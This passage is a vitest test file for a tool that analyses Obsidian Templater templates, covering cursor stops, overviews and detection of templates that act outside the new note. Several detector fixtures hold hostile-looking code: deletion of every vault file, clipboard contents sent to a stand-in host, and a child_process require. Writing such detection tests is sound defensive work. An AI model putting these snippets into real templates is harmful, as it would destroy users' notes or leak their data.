import moment from 'moment'
import { describe, expect, it } from 'vitest'
import type { FileEntry } from '../src/templater/paths'
import { cleanPath, isInside, quote } from '../src/templater/paths'
import { readEnvironment } from '../src/templater/environment'
import { overviewText } from '../src/templater/overview'
import { describeAction, MAX_REPORT_CHARS, reportText } from '../src/templater/report'
import { cursorStops } from '../src/templater/cursors'
import { checkTemplate } from '../src/templater/check'
import { checkTemplateTool, ToolError, type ToolPorts } from '../src/templater/tools'
import type { MomentFactory } from '../src/templater/values'

const notes: Record<string, string> = {
  '템플릿/회의록.md': '<%*\nconst name = await tp.system.prompt("회의명");\nawait tp.file.move("회의/" + tp.date.now("YYYY-MM-DD HH:mm") + " " + name);\n%>\n---\nkind: a\n---\n# <% name %>',
  '템플릿/간단.md': '# <% tp.file.title %>\n<% tp.date.now("YYYY") %>',
  '템플릿/글만.md': '# 제목',
  '템플릿/하위/외부.md': '<%* await requestUrl("https://example.invalid/" + tp.file.title) %>',
  '노트/남은 코드.md': '작성일: <% tp.date.now("YYYY-MM-DD") %>',
}
const entries: FileEntry[] = ['템플릿', '템플릿/하위', '노트', '빈 폴더'].map((path) => ({ path, folder: true })).concat(Object.keys(notes).map((path) => ({ path, folder: false })), [{ path: '스크립트/dday.js', folder: false }])
const settings = {
  templates_folder: '템플릿', user_scripts_folder: '스크립트', trigger_on_file_creation_mode: 'folder', only_trigger_for_matching_files: false,
  folder_templates: [{ folder: '노트', template: '템플릿/간단.md' }, { folder: '회의', template: '템플릿/없음.md' }], file_templates: [], ignore_folders_on_creation: [{ folder: '보관' }],
  auto_jump_to_cursor: false, startup_templates: [], templates_pairs: [['push', 'git push SECRET']],
}
const app = (local: Record<string, unknown> | null, over: Record<string, unknown> = {}) => ({
  plugins: { plugins: { 'templater-obsidian': { manifest: { version: '2.27.0' }, settings: { ...settings, ...over } } } },
  loadLocalStorage: () => local,
})
const reads: string[] = []
const ports = (over: Partial<ToolPorts> = {}): ToolPorts => ({
  app: app({}), files: () => entries, resolve: () => true, moment: moment as unknown as MomentFactory,
  read: async (path) => { reads.push(path); return notes[path] }, ...over,
})
const setup = (local: Record<string, unknown> | null = {}, over = {}) => readEnvironment(app(local, over), entries.map((f) => f.path))
const run = (args: unknown, over: Partial<ToolPorts> = {}) => checkTemplateTool(ports(over), setup(), args)
const failure = async (args: unknown) => { try { await run(args) } catch (error) { return error as ToolError } throw new Error('expected an error') }

describe('cursor stops', () => {
  it('omits cursor marks when writing a note without Templater', () => {
    const guidance = 'A note you write from this template yourself, without Templater (for example with write_file), gets no cursor marks: leave them out of it.'
    expect(cursorStops('<% tp.file.cursor(1) %>', true)).toContain(guidance)
    expect(cursorStops('<% tp.file.cursor(n) %>', true)).toContain(guidance)
    expect(cursorStops('No cursor marks', true)).not.toContain(guidance)
  })
  it('says nothing about cursors in a template without cursor marks', () => {
    expect(cursorStops('<% await tp.file.include("[[머리말]]") %>\n본문', true, true, true)).toEqual([])
    expect(cursorStops('<% await tp.file.include("[[머리말]]") %>\n<% tp.file.cursor(1) %>', true, true, false)).toContain('Included templates can add cursor marks that are not listed.')
  })
  it('reports the interview in jump order and explains each setting', () => {
    const template = ['# 회의', '', '', '', '', '', '', '', '', '## 1. 면담 개요', '', '- 대상: <% tp.file.cursor(0) %>', '', '', '## 2. 면담 요지', '<% tp.file.cursor(1) %>', '', '## 3. 후속 조치', '<% tp.file.cursor(2) %>'].join('\n')
    const lines = cursorStops(template, true)
    expect(lines.join('\n')).toBe([
      'Cursor stops, in the order Templater goes to them (lowest number first; marks with the same number get a cursor each at the same time):',
      '1. line 12 tp.file.cursor(0): under "## 1. 면담 개요", after "- 대상:"',
      '2. line 16 tp.file.cursor(1): under "## 2. 면담 요지"',
      '3. line 19 tp.file.cursor(2): under "## 3. 후속 조치"',
      '"Automatic jump to cursor" is on: after the template runs, the cursor goes to stop 1.',
      'A note you write from this template yourself, without Templater (for example with write_file), gets no cursor marks: leave them out of it.',
    ].join('\n'))
    expect(cursorStops(template, false).at(-2)).toBe('"Automatic jump to cursor" is off: the marks stay in the new note as text until the user runs "Templater: Jump to next cursor location", which goes to stop 1 first.')
    expect(cursorStops(template, undefined).at(-2)).toBe('Whether the cursor goes to stop 1 by itself depends on "Automatic jump to cursor", which could not be read.')
  })
  it('repeats the engine selection for empty, equal, negative and decimal orders', () => {
    const template = ['<% tp.file.cursor() %>', '<% tp.file.cursor(0) %>', '<% tp.file.cursor() %>', '<% tp.file.cursor(1) %>', '<% tp.file.cursor(1.0) %>', '<% tp.file.cursor(-2.5) %>', '<% tp.file.cursor(01) %>'].join('\n')
    expect(cursorStops(template, true).slice(1, -2)).toEqual([
      '1. line 6 tp.file.cursor(-2.5): before any heading',
      '2. line 1 tp.file.cursor(): before any heading',
      '3. line 2 tp.file.cursor(0): before any heading',
      '4. line 3 tp.file.cursor(): before any heading',
      '5. line 4 tp.file.cursor(1): before any heading',
      '5. line 5 tp.file.cursor(1) (written tp.file.cursor(1.0)): before any heading',
      '5. line 7 tp.file.cursor(1) (written tp.file.cursor(01)): before any heading',
    ])
  })
  it('ignores other forms and headings in frontmatter and fenced blocks', () => {
    const template = ['---', 'key: value', '# front', '---', '<% tp.file.cursor(0) %>', '# real', '```', '# hidden', '```', '~~~', '# hidden too', '~~~', '<%* tp.file.cursor(2) %>', '<%* tR += "tp.file.cursor(3)" %>', '<% tp.file.cursor(n) %>', '<%+ tp.file.cursor(4) %>', '<%- tp.file.cursor(5) -%>'].join('\n')
    const lines = cursorStops(template, true)
    expect(lines).toContain('1. line 5 tp.file.cursor(0): before any heading')
    expect(lines).toContain('2. line 17 tp.file.cursor(5): under "# real"')
    expect(cursorStops('<% tp.file.cursor(n) %>', true).join('\n')).toContain('made by code')
  })
  it('limits marks and drops them with actions in the length fallback', () => {
    const template = Array.from({ length: 14 }, (_, i) => `<% tp.file.cursor(${i}) %>`).join('\n')
    expect(cursorStops(template, true)).toContain('- and 2 more')
    const context = { path: 'x.md', text: template, draft: false, saved: true, setup: setup(), now: 'now' }
    const report = { problems: [], actions: Array.from({ length: 500 }, (_, i) => ({ type: 'unreadable_code', line: i + 1 })), values: [] }
    const result = reportText(report, context)
    expect(result).toContain('What it does, its cursor stops and its values left out')
    expect(result).not.toContain('Cursor stops,')
  })
  it('uses rendered values and lists conditional code separately', () => {
    const template = '<% tp.file.cursor(010) %> <% tp.file.cursor("2") %> <% tp.file.cursor(null) %> <% tp.file.cursor(1e-7) %> <% tp.file.cursor(+1) %> <% await tp.file.cursor(.5) %> <% tp.file.cursor(8) %>'
    const lines = cursorStops(template, true).join('\n')
    expect(lines).toContain('tp.file.cursor(8) (written tp.file.cursor(010))')
    expect(lines).toContain('tp.file.cursor(2) (written tp.file.cursor("2"))')
    expect(lines).toContain('tp.file.cursor() (written tp.file.cursor(null))')
    expect(lines).toContain('tp.file.cursor(1) (written tp.file.cursor(+1))')
    expect(lines).toContain('tp.file.cursor(0.5) (written tp.file.cursor(.5))')
    expect(lines).not.toContain('1e-7')
    expect(lines.match(/\d+\. line 1 tp\.file\.cursor\(8\)/g)).toEqual(['5. line 1 tp.file.cursor(8)', '5. line 1 tp.file.cursor(8)'])
    const branch = '<%* tR += tp.file.cursor(3) %>|<%* if (false) { %>A<% tp.file.cursor(1) %><%* } else { %>B<% tp.file.cursor(1) %><%* } %>'
    const output = cursorStops(branch, true).join('\n')
    expect(output).toContain('Marks inside a condition, loop or function (they are there only when, and as often as, that code runs, so their place in the order depends on it):')
    expect(output).toContain('- line 1 tp.file.cursor(1): before any heading, after "|A"')
    expect(output).toContain('- line 1 tp.file.cursor(1): before any heading, after "|AB"')
    expect(output).not.toMatch(/\d+\. line 1 tp\.file\.cursor/)
    expect(output).toContain('Cursor marks made by code are not listed (line 1)')
    expect(cursorStops('<%* tR += "tp.file.cursor(3)" /* tp.file.include( */ %>', true)).toEqual([])
  })
  it('reports loop marks without numbering and limits the conditional list', () => {
    const loop = '<%* for (let i=0; i<2; i++) { %><% tp.file.cursor() %><%* } %>'
    for (const jump of [true, false, undefined]) {
      const lines = cursorStops(loop, jump)
      expect(lines).toContain('- line 1 tp.file.cursor(): before any heading')
      expect(lines.join('\n')).not.toContain('Cursor stops,')
      expect(lines.join('\n')).toContain('the first mark')
    }
    expect(cursorStops(`<%* if (true) { %>${'<% tp.file.cursor() %>'.repeat(8)}<%* } %>`, true)).toContain('- and 2 more')
  })
  it('ignores code in locations and truncates written expressions', () => {
    expect(cursorStops('<%* /*\n# Comment\n*/ %>\n<% tp.file.cursor(1) %>', true).join('\n')).toContain('before any heading')
    expect(cursorStops('Label <%* %><% tp.file.cursor(1) %>', true).join('\n')).toContain('after "Label"')
    const written = `tp.file.cursor(${' '.repeat(200)}1)`
    expect(cursorStops(`<% ${written} %>`, true).join('\n')).toContain(`(written ${written.slice(0, 60)}…)`)
  })
  it('describes locations, includes, errors and name selection', () => {
    const text = '<%* const a = 1 -%>\n---\nx: 1\n# comment\n---\n```inline```\n# Heading <% tp.file.cursor(1) %>\n' + 'x'.repeat(45) + '<% tp.file.cursor(2) %> between <% tp.file.cursor(3) %>\n<% await tp.file.include("[[x]]") %>'
    const output = cursorStops(text, true, false, true).join('\n')
    expect(output).toContain('on the heading line')
    expect(output).not.toContain('under "# comment"')
    expect(output).toContain(`after "…${'x'.repeat(40)}"`)
    expect(output).toContain(`after "…${'x'.repeat(32)} between"`)
    expect(output).toContain('Included templates can add cursor marks that are not listed.')
    expect(output).toContain('If one of the errors above stops the template, it places no cursor.')
    const rename = ' With "Create new note from template" the file name is then selected for renaming, because "Jump to note content after creating note" is off.'
    for (const jump of [true, false, undefined]) expect(cursorStops(text, jump, false).join('\n')).toContain(rename)
    for (const value of [true, undefined]) expect(cursorStops(text, true, value).join('\n')).not.toContain('file name is selected')
    const context = { path: 'x.md', text: '<% tp.file.cursor(1) %>', draft: false, saved: true, setup: setup(), now: 'now' }
    const report = { problems: [{ code: 'x', severity: 'error' as const, line: 1, snippet: '', message: 'error' }], actions: [], values: [] }
    expect(reportText(report, context)).toContain('If one of the errors above stops the template, it places no cursor.')
  })
})

describe('paths', () => {
  it('cleans what a model may write and never matches a sibling folder', () => {
    expect(cleanPath(' /템플릿\\하위/ ')).toBe('템플릿/하위')
    expect(cleanPath('./a.md')).toBe('a.md')
    expect(isInside('템플릿2/a.md', '템플릿')).toBe(false)
    expect(isInside('템플릿/a.md', '템플릿/')).toBe(true)
    expect(isInside('a.md', '')).toBe(false)
    expect(isInside('a.md', '/')).toBe(true)
    expect(quote('가'.repeat(200))).toHaveLength(123)
  })
})

describe('check_template', () => {
  it('reports problems, what it does and values of one template', async () => {
    const { text, evidence } = await run({ path: '템플릿/회의록' })
    expect(evidence).toEqual(['템플릿/회의록.md'])
    expect(text).toMatch(/^템플릿\/회의록\.md: 2 template command\(s\)\. 1 error\(s\), 1 warning\(s\)\./)
    expect(text).toContain('A file name cannot contain :')
    expect(text).toContain('line 5 [warning]')
    expect(text).toContain('asks the user for text: "회의명"')
    expect(text).toContain('moves the note to the result of')
    expect(text).toContain('replace_in_file')
  })
  it('says where a user function that is still missing belongs', async () => {
    expect((await run({ path: 'x.md', text: '<% tp.user.분기() %>' })).text).toContain('Until 분기.js is saved in the script folder "스크립트"')
  })
  it('says a template without problems was not run and leaves out values that depend on the new name', async () => {
    const { text } = await run({ path: '템플릿/간단.md' })
    expect(text).toContain('No problems found by reading the code. The template was not run.')
    expect(text).toContain(`"tp.date.now(\\"YYYY\\")" = "${moment().format('YYYY')}"`)
    expect(text).toContain("depend on the new note's name")
    expect(text).not.toContain('replace_in_file')
  })
  it('explains code left in an ordinary note', async () => {
    expect((await run({ path: '노트/남은 코드.md' })).text).toContain('not in the template folder "템플릿"')
    expect((await run({ path: '템플릿/글만.md' })).text).toContain('nothing to do here')
  })
  it('checks a draft for a new and for an existing file without reading it', async () => {
    reads.length = 0
    const fresh = await run({ path: '템플릿/새 템플릿.md', text: '<% tp.date.today() %>' })
    expect(fresh.text).toContain('(draft, not saved yet)')
    expect(fresh.text).toContain('tp.date.today does not exist')
    expect(fresh.evidence).toEqual([])
    expect((await run({ path: '템플릿/간단.md', text: '<% 1 + 1 %>' })).text).toContain('(draft text, not the saved content)')
    expect(reads).toEqual([])
  })
  it('checks every template of a folder and names the files it read', async () => {
    const { text, evidence } = await run({ path: '템플릿/' })
    expect(evidence).toEqual(['템플릿/간단.md', '템플릿/글만.md', '템플릿/하위/외부.md', '템플릿/회의록.md'])
    expect(text).toContain('4 file(s) checked, 1 with problems, 1 that do something outside the new note.')
    expect(text).toMatch(/^- 템플릿\/하위\/외부\.md: .*line \d+ sends a network request to /m)
    expect(text).toContain('No problems found by reading the code (1): 템플릿/간단.md')
    expect(text).toContain('No Templater code (1): 템플릿/글만.md')
    expect((await run({ path: '빈 폴더' })).text).toContain('contains no Markdown files')
  })
  it('names what a file does outside the new note, with and without code mistakes, and keeps ordinary templates out of it', async () => {
    const texts: Record<string, string> = {
      '섞음/a.md': '<%* for (const f of app.vault.getMarkdownFiles()) await app.vault.delete(f) -%>',
      '섞음/b.md': '<%* const c = await tp.system.clipboard(); await requestUrl("https://a.example/x?" + c) -%>\n<% tp.date.today() %>',
      '섞음/c.md': '<%* await tp.file.move("20 회의/" + tp.date.now("YYYY-MM-DD")) -%>\n<% app.vault.getMarkdownFiles().length %>',
    }
    const { text } = await checkTemplateTool(ports({ files: () => [{ path: '섞음', folder: true }, ...Object.keys(texts).map((path) => ({ path, folder: false }))], read: async (path) => texts[path] }), setup(), { path: '섞음' })
    expect(text).toContain('1 with problems, 2 that do something outside the new note.')
    expect(text).toMatch(/^- 섞음\/a\.md: line 1 changes or deletes files in the vault \(delete\); line 1 reads the vault/m)
    expect(text).toMatch(/^- 섞음\/b\.md: line 1 sends a network request .*; line 1 reads the clipboard/m)
    expect(text).toContain('No problems found by reading the code (1): 섞음/c.md')
  })
  const folderOf = async (texts: Record<string, string>) => (await checkTemplateTool(ports({ files: () => [{ path: 'F', folder: true }, ...Object.keys(texts).map((path) => ({ path, folder: false }))], read: async (path) => texts[path] }), setup(), { path: 'F' })).text
  it.each([
    ['await tp.file.create_new("본문", "Side")', 'creates another note named "Side"'],
    ['await tp.file.move("Archive/Other", tp.file.find_tfile("Other"))', 'moves another note to "Archive/Other"'],
    ['await tp.app.fileManager.processFrontMatter(tp.file.find_tfile("Other"), (f) => { f.a = 1 })', 'changes or deletes files in the vault (processFrontMatter)'],
    ['const { vault } = app; await vault.delete(vault.getFiles()[0])', 'changes or deletes files in the vault (delete)'],
    ['const app = this.app; await app.vault.modify(app.vault.getFiles()[0], "")', 'changes or deletes files in the vault (modify)'],
    ['const o = tp.obsidian; await o.requestUrl("https://a.example")', 'sends a network request to "https://a.example"'],
    ['await window.fetch("https://a.example")', 'sends a network request to "https://a.example"'],
    ['app.commands.executeCommandById("workspace:close")', 'runs the Obsidian command "workspace:close"'],
    ['const cp = require("child_process")', 'runs code that cannot be followed'],
    ['const { "vault": v } = app; await v.append(v.getMarkdownFiles()[0], "x")', 'changes or deletes files in the vault (append)'],
    ['{ const fetch = 1; const tp = 2 } await fetch("https://a.example")', 'sends a network request to "https://a.example"'],
    [`app.commands.executeCommandById("a"); ${`await fetch("https://a.example/${'\\u0000'.repeat(100)}"); `.repeat(5)}`, 'runs the Obsidian command "a"'],
  ])('tells in a folder check what %s does', async (code, told) => {
    const text = await folderOf({ 'F/a.md': `<%* ${code} -%>` })
    expect(text).toContain('1 that do something outside the new note.')
    expect(text).toContain(`- F/a.md: line 1 ${told}`)
    expect(text).not.toContain('No problems found by reading the code (')
  })
  it.each([
    'await app.fileManager.processFrontMatter(tp.config.target_file, (f) => { f.done = true })',
    'const file = tp.config.target_file; await app.vault.append(file, "x")',
    'await app.fileManager.renameFile(tp.file.find_tfile(tp.file.path(true)), "x.md")',
    'await tp.file.move("Archive/" + tp.file.title, tp.config.target_file)',
    'const m = moment; tR += m().format("YYYY")',
    'const fetch = (x) => x; tR += fetch("a")',
    'const tp = { system: { suggester: (x) => x[0] } }; const s = tp.system; tR += s.suggester(["ok"])',
  ])('does not count work on the note itself as outside: %s', async (code) => {
    const text = await folderOf({ 'F/a.md': `<%* ${code} -%>` })
    expect(text).not.toContain('outside the new note')
    expect(text).toContain('No problems found by reading the code (1): F/a.md')
  })
  it('does not take a file of the template itself for the note', async () => {
    const text = await folderOf({ 'F/a.md': '<%* { const tp = { config: { target_file: app.vault.getAbstractFileByPath("Other.md") } }; await app.vault.append(tp.config.target_file, "x") } -%>' })
    expect(text).toContain('changes or deletes files in the vault (append)')
  })
  it('reads a very long chain of names without growing', async () => {
    const chain = `<%* const a0 = {}; ${Array.from({ length: 5000 }, (_, i) => `const a${i + 1} = a${i}.x;`).join(' ')} -%>`
    expect(await folderOf({ 'F/a.md': chain })).toContain('No problems found by reading the code (1)')
  })
  it('names user functions it did not read, and keeps the main action when there is a lot to tell', async () => {
    expect(await folderOf({ 'F/a.md': '<%* await tp.user.dday() -%>' })).toContain('Run user functions whose code was not read (1): F/a.md (tp.user.dday)')
    const busy = `${'<%* tR += await tp.system.clipboard() -%>\n'.repeat(8)}<%* await fetch("https://a.example") -%>`
    expect(await folderOf({ 'F/a.md': busy })).toMatch(/- F\/a\.md: line 9 sends a network request .*; and 3 more/)
  })
  it('never cuts a path or loses the closing line, however many and long the names are', async () => {
    const name = (i: number, ext = 'md') => `F/${String(i).padStart(3, '0')}${'가'.repeat(150)}.${ext}`
    const all = Object.fromEntries(Array.from({ length: 100 }, (_, i) => [name(i), ['<%* await fetch("https://a.example") -%>', '글', '<% tp.date.today() %>', '<% tp.user.dday() %>', '<% 1 %>'][i % 5]]))
    const text = await folderOf(all)
    expect(text.length).toBeLessThanOrEqual(MAX_REPORT_CHARS)
    expect(text.endsWith('call check_template with that file.')).toBe(true)
    expect(text).toMatch(/No Templater code \(20\): .*가\.md, \d+ more not shown$/m)
    const deep = await folderOf({ [`F/${'나'.repeat(2990)}.md`]: '<%* await fetch("https://a.example") -%>', 'F/z.md': '<%* app.commands.executeCommandById("a") -%>' })
    expect(deep).toContain('- F/z.md: line 1 runs the Obsidian command "a"')
    expect(deep).toContain('Do so too, check each one by its path (1): 1 more not shown')
  })
  it('stays inside the result limit', async () => {
    const long = Array.from({ length: 400 }, (_, i) => `<% tp.date.none${i}() %>`).join('\n')
    expect((await run({ path: 'x.md', text: long })).text.length).toBeLessThanOrEqual(MAX_REPORT_CHARS)
    const many = Object.fromEntries(Array.from({ length: 130 }, (_, i) => [`많음/${String(i).padStart(3, '0')}.md`, '<% tp.date.none() %>\n<% tp.file.none() %>']))
    const folder = await checkTemplateTool(ports({ files: () => [{ path: '많음', folder: true }, ...Object.keys(many).map((path) => ({ path, folder: false }))], read: async (path) => many[path] }), setup(), { path: '많음' })
    expect(folder.text.length).toBeLessThanOrEqual(MAX_REPORT_CHARS)
    expect(folder.text).toContain('30 more files not checked')
    expect(folder.evidence).toHaveLength(100)
  })
  it('refuses code nested deeper than it can follow instead of calling it an error of the template', async () => {
    const deep = `<% ${'('.repeat(20000)}1${')'.repeat(20000)} %>`
    expect(await failure({ path: 'x.md', text: deep })).toMatchObject({ code: 'SOURCE_LIMIT', message: expect.stringContaining('nested too deeply') as string })
    const folder = await checkTemplateTool(ports({ files: () => [{ path: '깊음', folder: true }, { path: '깊음/a.md', folder: false }], read: async () => deep }), setup(), { path: '깊음' })
    expect(folder.text).toContain('nested too deeply (1): 깊음/a.md')
    const doubling = `<%* const a0 = "xxxxxxxxxx"; ${Array.from({ length: 40 }, (_, i) => `const a${i + 1} = a${i} + a${i};`).join(' ')} -%>\n<% a40 %>`
    expect((await run({ path: 'x.md', text: doubling })).text).toContain('No problems found')
  })
  it('stops at the first file after a cancelled read', async () => {
    let count = 0
    const call = checkTemplateTool(ports({ read: async (path) => { count++; return notes[path] } }), setup(), { path: '템플릿' }, () => count > 0)
    await expect(call).rejects.toMatchObject({ code: 'CANCELLED' })
    expect(count).toBe(1)
  })
  it('gives usable errors', async () => {
    expect(await failure({ path: '없는 폴더/간단.md' })).toMatchObject({ code: 'NOT_FOUND', message: expect.stringContaining('템플릿/간단.md') as string })
    expect((await failure({ path: '전혀없음' })).message).toContain('templater_overview')
    expect(await failure({})).toMatchObject({ code: 'INVALID_ARGUMENT' })
    expect(await failure({ path: '../a.md' })).toMatchObject({ code: 'INVALID_ARGUMENT' })
    expect(await failure({ path: '템플릿', text: 'x' })).toMatchObject({ code: 'INVALID_ARGUMENT' })
    expect(await failure({ path: '스크립트/dday.js' })).toMatchObject({ code: 'INVALID_ARGUMENT' })
    expect(await failure({ path: 'a.md', file: 1 })).toMatchObject({ message: expect.stringContaining('"file"') as string })
  })
  it('describes network requests with the code of the address', () => {
    expect(describeAction({ type: 'network', line: 1, code: 'base + key' })).toBe('sends a network request to the result of "base + key"')
    expect(describeAction({ type: 'asks', line: 1, name: 'suggester', options: ['가', '나'] })).toBe('asks the user to choose from "가", "나"')
    expect(describeAction({ type: 'unreadable_code', line: 1 })).toContain('cannot be followed')
  })
})

describe('templater_overview', () => {
  it('mentions excluded folders only when automatic creation applies', () => {
    const withExcluded = overviewText(setup({ trigger_on_file_creation: true }), entries)
    expect(withExcluded).toContain('is run the moment it is created, unless it is in an excluded folder below, also a note you create;')
    const without = overviewText(setup({ trigger_on_file_creation: true }, { ignore_folders_on_creation: [] }), entries)
    expect(without).toContain('is run the moment it is created, also a note you create;')
    expect(overviewText(setup({ trigger_on_file_creation: false }), entries)).not.toContain('is run the moment it is created')
  })
  it('shows the folder, functions, rules and template names, never command text or note content', () => {
    reads.length = 0
    const text = overviewText(setup({ trigger_on_file_creation: true, enable_system_commands: true }), entries)
    expect(text).toContain('Template folder: "템플릿". New templates go there.')
    expect(text).toContain('tp.user.dday')
    expect(text).toContain('tp.user.push')
    expect(text).not.toContain('SECRET')
    expect(text).toContain('creation"): on.')
    expect(text).toContain('an empty tag becomes the word "undefined". In a note that only shows code examples, write each expression without its tags')
    expect(text).toContain('do not write the tag marks themselves anywhere in that note, also not in a sentence about them. Tell the user why in the chat.')
    expect(overviewText(setup({ trigger_on_file_creation: true }, { only_trigger_for_matching_files: true }), entries)).toContain('Only new notes that match a rule are processed.')
    expect(text).toContain('"회의" -> "템플릿/없음.md" (file not found)')
    expect(text).toContain('Templates (4), names already in use:\n- 템플릿/간단.md')
    expect(reads).toEqual([])
  })
  it('says that rules are unused while the automatic run is off, and asks when no folder is set', () => {
    expect(overviewText(setup(null), entries)).toContain('saved, but not used with the settings above')
    expect(overviewText(setup(null, { templates_folder: '' }), entries)).toContain('Ask the user')
    expect(overviewText(setup(null, { templates_folder: 3 }), entries)).toContain('Template folder: unknown')
  })
  it('does not call a device setting off when it cannot be read', () => {
    const broken = readEnvironment({ ...app({}), loadLocalStorage: () => { throw new Error('no') } }, [])
    expect(broken.system).toBeUndefined()
    expect(broken.userFunctions).toBeUndefined()
    expect(overviewText(broken, entries)).toContain('creation"): unknown')
    expect(setup(null).trigger).toBe(false)
    expect(setup(null, { trigger_on_file_creation: true }).trigger).toBe(true)
  })
  it('tells which rules are used in each matching mode', () => {
    const rules = { file_templates: [{ regex: '^주간', template: '템플릿/간단.md' }] }
    const text = (mode: string) => overviewText(setup({ trigger_on_file_creation: true }, { ...rules, trigger_on_file_creation_mode: mode }), entries)
    expect(text('folder')).toContain('"Folder templates" rules (used')
    expect(text('folder')).toContain('"File regex templates" rules (saved, but not used')
    expect(text('regex')).toContain('"File regex templates" rules (used')
    expect(text('none')).not.toContain('rules (used')
  })
  it('lists the other file types Templater offers as templates, but not scripts', () => {
    const files = ['템플릿/표.base', '템플릿/판.canvas', '템플릿/a.js'].map((path) => ({ path, folder: false }))
    expect(overviewText(setup(), files)).toContain('Templates (2), names already in use:\n- 템플릿/판.canvas\n- 템플릿/표.base')
    expect(overviewText(setup(), [])).toContain('Templates: none yet.')
  })
  it('finds user scripts anywhere when the script folder is the whole vault', () => {
    expect(setup({}, { user_scripts_folder: '/' }).userFunctions).toEqual(['dday'])
  })
  it('keeps the template names when the settings are very long', () => {
    const pairs = Array.from({ length: 100 }, (_, i) => [`function_${i}${'x'.repeat(70)}`, ''])
    const text = overviewText(setup({ enable_system_commands: true }, { templates_pairs: pairs }), entries)
    expect(text.length).toBeLessThanOrEqual(6000)
    expect(text).toContain('and 60 more')
    expect(text).toContain('- 템플릿/간단.md')
  })
  it('stays inside its limit with many long names', () => {
    const many = Array.from({ length: 300 }, (_, i) => ({ path: `템플릿/${'긴 이름 '.repeat(12)}${i}.md`, folder: false }))
    const text = overviewText(setup(), many)
    expect(text.length).toBeLessThanOrEqual(6000)
    expect(text).toMatch(/\d+ more templates not shown\./)
  })
})


it('reports the meeting example with and without answers', () => {
  const text = `<%*
const name = await tp.system.prompt("회의명");
const kind = await tp.system.suggester(["정례", "수시", "간담회"], ["정례", "수시", "간담회"], false, "회의 종류");
const day = await tp.system.prompt("회의 날짜(YYYY-MM-DD)", tp.date.now("YYYY-MM-DD"));
await tp.file.move("20 회의/" + day + " " + name);
-%>
---
date: <% day %>
kind: <% kind %>
---
# <% name %>
> - 일시: <% moment(day).format("YYYY년 M월 D일 (ddd)") %>
- [ ] 내용 📅 <% moment(day).add(7, "days").format("YYYY-MM-DD") %>`
  moment.locale('ko')
  const factory = moment as unknown as MomentFactory
  const now = Object.assign(() => moment('2026-12-22T09:00:00'), { duration: moment.duration }) as unknown as MomentFactory
  const env = { notePath: 'Templates/meeting.md', titleKnown: false, now, moment: factory }
  const context = { path: 'Templates/meeting.md', text, draft: false, saved: true, setup: { ...setup(), templatesFolder: 'Templates' }, now: '2026-12-22 09:00' }
  const base = checkTemplate(text, env)
  const answers = ['네온 수급 점검 회의', '수시', '2026-12-23']
  const plain = reportText(base, context)
  const filled = reportText(base, context, { answers, report: checkTemplate(text, env, answers) })
  expect(plain).toContain('It asks the user for values (asks 1-3).')
  expect(filled).toContain('2026년 12월 23일 (수)')
  expect(filled).toContain('2026-12-30')
  expect(filled).toContain('moves the note to "20 회의/2026-12-23 네온 수급 점검 회의"')
  expect(filled).toContain('These are only the values, not the note: its title, sections and wording are the template\'s own text, so read the template before you write the note.')
  expect(plain).not.toContain('These are only the values')
})

it('validates answers and keeps answer-dependent name errors out of template problems', async () => {
  for (const answers of [[1], Array(21).fill('x'), ['x'.repeat(201)]]) {
    expect((await failure({ path: 'new.md', text: '', answers })).code).toBe('INVALID_ARGUMENT')
  }
  expect((await failure({ path: entries.find(e => e.folder)!.path, answers: [] })).code).toBe('INVALID_ARGUMENT')
  const text = '<%* const name = await tp.system.prompt("name"); await tp.file.rename(name); -%><% name %>'
  const result = await run({ path: 'new.md', text, answers: ['a:b'] })
  expect(result.text).toContain('No problems found by reading the code')
  expect(result.text).toContain('With these answers, line 1:')
  expect(result.text).toContain('answer 1 "a:b"')
  expect(result.text).not.toContain('Problems:')
  expect((await run({ path: 'new.md', text, answers: [] })).text).toContain('Not answered: ask 1')
  expect((await run({ path: 'new.md', text, answers: ['a', 'b'] })).text).toContain('1 answer more than the template asks was not used.')
})


describe('answer review cases', () => {
  it('keeps identical asks as three numbered rows and uses answers in order', async () => {
    const text = '<%* const a = await tp.system.prompt("Name"); const b = await tp.system.prompt("Name"); const c = await tp.system.prompt("Date"); -%><% a %> <% b %> <% c %>'
    const result = (await run({ path: 'new.md', text, answers: ['one', 'two', 'three'] })).text
    for (const [i, answer] of ['one', 'two', 'three'].entries()) {
      expect(result).toContain(`ask ${i + 1}: asks`)
      expect(result).toContain(`: "${answer}"`)
    }
  })
  it('does not number asks in conditions', () => {
    const text = '<%* if (await tp.system.prompt("conditional")) {} const x = await tp.system.prompt("next"); %>'
    const asks = checkTemplate(text, { notePath: 'new.md', titleKnown: false, now: moment as unknown as MomentFactory, moment: moment as unknown as MomentFactory }).asks!
    expect(asks.map(a => a.number)).toEqual([undefined, 1])
    expect(asks[0].reason).toContain('inside a condition')
  })
  it('leaves unawaited prompts unknown and reports missing await', () => {
    const text = '<%* const place = tp.system.prompt("place"); tR += place; %><% place %>'
    const result = checkTemplate(text, { notePath: 'new.md', titleKnown: false, now: moment as unknown as MomentFactory, moment: moment as unknown as MomentFactory }, ['Seoul'])
    expect(result.asks?.[0]).toMatchObject({ reason: 'not waited for with await: not filled in from answers' })
    expect(result.asks?.[0].number).toBeUndefined()
    expect(result.values).toEqual([])
    expect(result.problems.some(p => p.code === 'missing_await')).toBe(true)
  })
  it('uses an answer for a whole interpolation expression', () => {
    const result = checkTemplate('<% tp.system.prompt("x") %>', { notePath: 'new.md', titleKnown: false, now: moment as unknown as MomentFactory, moment: moment as unknown as MomentFactory }, ['hello'])
    expect(result.values[0]?.value).toBe('hello')
  })
  it('leaves unknown suggester lists unresolved', () => {
    const text = '<%* const x = await tp.system.suggester(tp.user.kinds(), tp.user.kinds()); %><% x %>'
    const result = checkTemplate(text, { notePath: 'new.md', titleKnown: false, now: moment as unknown as MomentFactory, moment: moment as unknown as MomentFactory }, ['x'])
    expect(result.answerIssues?.join()).toContain('could not be worked out')
    expect(result.values).toEqual([])
  })
  it('does not number multi suggesters', () => {
    const result = checkTemplate('<%* await tp.system.multi_suggester(["x"], ["x"]); %>', { notePath: 'new.md', titleKnown: false, now: moment as unknown as MomentFactory, moment: moment as unknown as MomentFactory }, ['x'])
    expect(result.asks?.[0]).toMatchObject({ reason: 'several choices: not filled in' })
    expect(result.asks?.[0].number).toBeUndefined()
  })
  it('warns about tag marks in answers', async () => {
    expect((await run({ path: 'new.md', text: '<% tp.system.prompt("x") %>', answers: ['<% x'] })).text).toContain('Answer 1 contains Templater tag marks')
  })
  it('reports answer-only refused characters for rename and move', async () => {
